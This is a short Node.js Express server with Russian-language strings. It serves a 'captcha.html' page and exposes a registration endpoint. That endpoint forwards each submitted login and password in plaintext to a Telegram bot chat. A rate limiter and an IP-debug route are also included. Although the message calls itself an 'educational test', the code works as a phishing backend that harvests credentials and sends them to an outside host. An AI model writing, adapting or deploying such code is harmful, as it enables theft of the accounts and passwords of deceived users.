const express = require('express');
const app = express();
const rateLimit = require('express-rate-limit');
app.set('trust proxy', 2);
app.get('/debug-ip', (req, res) => {
    res.json({
        ip: req.ip,
        forwardedFor: req.headers['x-forwarded-for']
    });
});
const loginLimiter = rateLimit({
    windowMs: 15 * 60 * 1000,
    max: 10,
    message: { error: 'Слишком много попыток. Попробуйте позже.' }
});
const PORT = process.env.PORT ||3000;

// ⚠️ ВСТАВЬ СЮДА СВОИ ЗНАЧЕНИЯ
const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID   = process.env.CHAT_ID;

app.use(express.json());
app.use(express.static(__dirname));
app.get('/', (req, res) => { res.sendFile(__dirname + '/captcha.html'); });
app.post('/api/register', loginLimiter, async (req, res) => {
    const { login, displayName, password } = req.body || {};
    if (!login || !password) return res.status(400).json({ error: 'empty' });

    const text = `🔐 Учебный тест\nЛогин: ${login}\nПароль: ${password}\nВремя: ${new Date().toLocaleString('ru-RU')}`;

    try {
        const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: CHAT_ID, text, parse_mode: 'HTML' })
        });
        if (!r.ok) return res.status(500).json({ error: 'tg failed' });
        res.json({ ok: true });
    } catch (e) {
        console.error(e);
        res.status(500).json({ error: 'tg error' });
    }
});

app.listen(PORT, () => console.log(`Открой http://localhost:${PORT}`));